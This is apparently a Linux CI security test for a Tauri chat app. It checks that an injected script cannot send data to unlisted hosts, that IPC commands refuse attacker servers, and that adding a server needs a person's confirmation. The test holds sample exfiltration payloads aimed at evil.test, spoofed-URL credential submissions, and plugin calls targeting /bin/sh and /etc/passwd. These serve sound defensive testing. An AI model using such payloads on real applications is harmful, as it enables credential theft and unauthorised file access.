"""A hostile script in the real app: nothing may reach a host that isn't on the app's list, and only a person can add one.

    pnpm build && cp tests/escape/worker.js build/
    cargo build --locked --features tauri/custom-protocol --manifest-path src-tauri/Cargo.toml
    sudo xvfb-run -a dbus-run-session -- python3 tests/escape/test.py src-tauri/target/debug/delta

Linux only. Needs webkit2gtk-driver, xvfb, openbox, xdotool and openssl. What it checks is described in SECURITY.md, "Which servers
the app talks to". It changes /etc/hosts and the certificates this machine trusts, so it only runs in CI or in a container.
"""

import json
import os
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import urlsplit

if not (os.environ.get('CI') or os.path.exists('/.dockerenv')):
    sys.exit('Only in CI or in a container: this changes /etc/hosts and the certificates this machine trusts.')

import net
from app import LIST, App, press, question, questions

OFFICIAL = 'https://api.deltaapp.net'
SERVER = 'https://api.chat.test'
ATTACKS = Path(__file__).with_name('attacks.js').read_text()
# pictures may come from any https host, and a connection may be opened early (SECURITY.md, "What this does not stop")
KNOWN = {'GET /img', 'GET /css-image', 'GET /link-icon', 'tcp connection'}
failed = []


def check(name, ok, detail=None):
    print(('PASS ' if ok else 'FAIL ') + name + ('' if ok else f'\n     {detail}'), flush=True)
    if not ok:
        failed.append(name)


def attack(only=None):
    """Lets the script loose. Returns what it says happened, and what reached the other side although it must not."""
    net.evil.clear()
    app.js(ATTACKS)
    said = app.run('return await window.attack(...args)', f'https://{net.EVIL}', SERVER, only)
    time.sleep(1.5)
    return said, [what for what in net.evil if what not in KNOWN]


def reaches(server):
    return app.run('return (await (await fetch(args[0])).json()).ok', f'{server}/ok') is True


def open_page():
    app.js("location.assign('/')")
    time.sleep(1)
    app.ready()


net.up()
subprocess.Popen(['openbox'], stderr=subprocess.DEVNULL)
app = App(sys.argv[1])
check('the app shows the sign-in screen', app.ready())

print('\n# What the app serves')
connect = f"connect-src 'self' ipc: {OFFICIAL} wss://api.deltaapp.net"
check('the page knows its list', app.servers() == [OFFICIAL], app.servers())
check('its policy allows exactly that', connect in app.policy().split('; '), app.policy())
check('it reaches the server on the list', reaches(OFFICIAL))
native = "const c = Object.getOwnPropertyDescriptor(window, 'confirm'); return /native code/.test(c.value) && !c.writable && !c.configurable"
check("confirm() is the page's own", app.js(native))
files = ['/', '/settings', '/app/overlay', '/no/such/page', '/theme-init.js', '/delta.svg', '/worker.js']
served = app.run('return await Promise.all(args[0].map(async (f) => { const r = await fetch(f); return [r.headers.get("content-type"), r.headers.get("content-security-policy")]; }))', files)
for file, (kind, policy) in zip(files, served):
    parts = (policy or '').split('; ')
    ok = connect in parts if kind.startswith('text/html') else parts[0] == "default-src 'self'" and 'http' not in policy
    check(f'{file} has a policy', ok, [kind, policy])
check('the worker of this test was copied into the build', 'javascript' in served[-1][0], served[-1])

print('\n# A script in the page')
said, leaks = attack()
print(json.dumps(said, indent=2))
check('nothing gets out', not leaks, leaks)
check('except pictures, so the other side does listen', 'GET /img' in net.evil, net.evil)
check('a worker made from a file of the app is refused', said['app-worker'].startswith('refused'), said['app-worker'])
check('there is no WebRTC in any frame', {said[k] for k in said if k.startswith('webrtc')} == {'no such API'}, said)
check('no window opened', len(app.windows()) <= 2, app.windows())

print('\n# Leaving the page')
ways = {
    'a link': 'location.href = "https://evil.test/link"',
    'replace': 'location.replace("https://evil.test/replace")',
    'a refresh': 'document.head.insertAdjacentHTML("beforeend", "<meta http-equiv=refresh content=\'0;url=https://evil.test/refresh\'>")',
    'a form': 'const f = document.createElement("form"); f.action = "https://evil.test/form"; f.method = "post"; document.body.append(f); f.submit()',
    'data:': 'location.href = "data:text/html,<script>fetch(\'https://evil.test/data\')</script>"',
    'blob:': 'location.href = URL.createObjectURL(new Blob(["<script>fetch(\'https://evil.test/blob\')</script>"], { type: "text/html" }))',
    'a server on this machine that has the name of the app': 'location.href = "http://tauri.localhost:8888/"',
    'another host of the app': 'location.href = "tauri://elsewhere/"',
}
for name, code in ways.items():
    net.evil.clear()
    app.js(code)
    time.sleep(1)
    check(f'{name} goes nowhere', not net.evil and urlsplit(app.url())[:2] == ('tauri', 'localhost'), [net.evil, app.url()])

print('\n# The commands')
net.evil.clear()
net.seen.clear()
credentials = {'username': 'secret', 'password': 'secret'}
for server in [f'https://{net.EVIL}', net.EVIL, f'{OFFICIAL}@{net.EVIL}', f'{OFFICIAL}.{net.EVIL}', f'https://{net.EVIL}/{OFFICIAL}', SERVER]:
    for command in ['auth_login', 'auth_register', 'auth_refresh', 'auth_logout']:
        answer = app.invoke(command, {'server': server, 'credentials': credentials})
        if (answer.get('error') or {}).get('kind') != 'rejected':
            check(f'{command} refuses {server}', False, answer)
check('sign-in, sign-up, refresh and sign-out go to no other server', not net.evil and not net.seen, [net.evil, net.seen])
proxy = f'http://{net.EVIL}:8888'
request = {'method': 'GET', 'url': f'{OFFICIAL}/v1/info', 'headers': [], 'data': None, 'proxy': {'all': proxy}}
for command, args in {
    'plugin:http|fetch': {'clientConfig': request},
    'plugin:updater|check': {'proxy': proxy, 'headers': [['x', 'secret']]},
    'plugin:dialog|message': {'message': 'Connect?'},
    'plugin:webview|create_webview_window': {'options': {'label': 'x', 'url': f'https://{net.EVIL}/window'}},
    'plugin:opener|open_path': {'path': '/bin/sh'},
    # on Windows a path can be \\host\share, and that host is then asked for the file
    'plugin:opener|reveal_item_in_dir': {'paths': ['/etc/passwd']},
    'plugin:image|from_path': {'path': '/etc/passwd'},
}.items():
    answer = app.invoke(command, args)
    check(f'{command} is not for the page', 'not allowed' in str(answer) or 'not found' in str(answer), answer)
app.invoke('update_available', {'proxy': proxy, 'endpoints': [f'https://{net.EVIL}/latest.json'], 'headers': [['x', 'secret']]})
check('looking for an update takes nothing from the page', not net.evil, net.evil)

print('\n# The question')
app.start('server_add', {'address': net.EVIL})
window = question()
check('a script that wants a server makes the system ask', window)
check('nothing is sent before the answer', not net.evil, net.evil)
wait = {'error': {'kind': 'wait'}}
second = app.run('return await window.__TAURI_INTERNALS__.invoke("server_add", { address: "x.test" }).catch((error) => ({ error }))')
check('there is one question at a time', second == wait, second)
time.sleep(1.3)
press(window, 'Escape')
answer = app.answer()
check('Escape is a no', answer == {'error': {'kind': 'declined'}} and not net.evil and app.servers() == [OFFICIAL], [answer, net.evil])
answer = app.invoke('server_add', {'address': net.EVIL})
check('after a no there is a pause', answer == wait and not questions(), answer)

for key in ['Return', 'space']:  # somebody is typing a message, and doesn't look
    time.sleep(5)
    app.start('server_add', {'address': net.EVIL})
    window = question()
    time.sleep(1.3)
    press(window, key)
    answer = app.answer()
    check(f'{key} is a no', answer == {'error': {'kind': 'declined'}} and not net.evil, [answer, net.evil])
time.sleep(9)
app.start('server_add', {'address': net.EVIL})
press(question(), 'Tab', 'Return')
check('a yes that comes too fast is asked again', app.answer(1) is None and question() and not net.evil, net.evil)
time.sleep(1.3)
press(question(), 'Escape')
app.answer()

time.sleep(17)
for host, kind in {
    'shop.test': 'not_delta',
    'old.test': 'too_old',
    'new.test': 'too_new',
    'badcert.test': 'certificate',
    'no-such-host.test': 'not_found',
    'busy.test': 'unreachable',
}.items():
    answer = app.add(host, True)
    check(f'{host}: {kind}', answer == {'error': {'kind': kind}}, answer)
net.seen.clear()
answer = app.add('points-away.test', True, False)
asked = [host for host, *_ in net.seen]
check('a domain that leads to another one needs a second yes', answer == {'error': {'kind': 'declined'}} and 'elsewhere.test' not in asked, [answer, asked])
net.seen.clear()
time.sleep(4)
answer = app.add('sends-away.test', True)
asked = [host for host, *_ in net.seen]
check('a redirect to another domain is not followed', answer == {'error': {'kind': 'not_delta'}} and 'elsewhere.test' not in asked, [answer, asked])

print('\n# A new server')
answer = app.add('Chat.Test', True)
check('a domain leads to its server', answer == {'ok': SERVER} and json.loads(LIST.read_text()) == [SERVER], answer)
check('the page that is open does not reach it', not reaches(SERVER))
open_page()
check('a new page knows it', app.servers() == [OFFICIAL, SERVER], app.servers())
check('and reaches it', reaches(SERVER))
socket = 'return await new Promise((r) => { const w = new WebSocket(args[0]); w.onopen = () => r("open"); w.onerror = () => r("refused"); })'
check('its socket too', app.run(socket, 'wss://api.chat.test/v1/ws') == 'open')
said, leaks = attack()
check('it can not pass a request on to another host', not leaks and said['redirect'].startswith('refused'), [leaks, said['redirect']])

print('\n# The overlay')
main = next(w for w in app.windows() if (app.switch(w), 'overlay' not in app.url())[1])
overlay = next(w for w in app.windows() if w != main)
app.switch(overlay)
check('it has a policy', "connect-src 'self' ipc:" in app.policy(), app.policy())
said, leaks = attack(['fetch', 'fetch-nocors', 'xhr', 'websocket', 'beacon', 'blob-worker', 'app-worker', 'webrtc-stun', 'iframe', 'link-prefetch'])
check('nothing gets out of it', not leaks, leaks)
for command in ['server_add', 'server_remove', 'auth_refresh', 'update_available']:
    answer = app.invoke(command, {'address': net.EVIL, 'server': OFFICIAL})
    check(f'{command} is not for it', 'not allowed' in str(answer), answer)
app.switch(main)

print('\n# A name on the list that leads to another machine')
net.point('api.chat.test', net.HOSTS[net.EVIL])
net.evil.clear()
# a running app holds connections and looked up names. Killing WebKit's network process for that took the page with it
app.close()
time.sleep(2)
app = App(sys.argv[1], keep_list=True)
check('the app starts again', app.ready())
reached = reaches(SERVER)
answer = app.invoke('auth_login', {'server': SERVER, 'credentials': credentials})
check('it gets nothing, as the certificate is not for that name', not reached and set(net.evil) <= {'tcp connection'}, net.evil)
check('and sign-in fails', answer == {'error': {'kind': 'transient'}}, answer)
net.point('api.chat.test', net.HOSTS['api.chat.test'])

print('\n# Taking a server away')
app.start('server_remove', {'server': OFFICIAL})
time.sleep(2)
app.ready()
check('those of the build stay', app.servers() == [OFFICIAL, SERVER], app.servers())
app.js('window.onbeforeunload = () => "stay"; window.before = true')
app.start('server_remove', {'server': SERVER})
time.sleep(2)
app.ready()
check('the page that was open is replaced', not app.js('return window.before') and app.servers() == [OFFICIAL], app.servers())
check('and reaches the server no longer', not reaches(SERVER))
app.close()

print(f'\n{len(failed)} failed: {failed}' if failed else '\nall passed')
sys.exit(bool(failed))
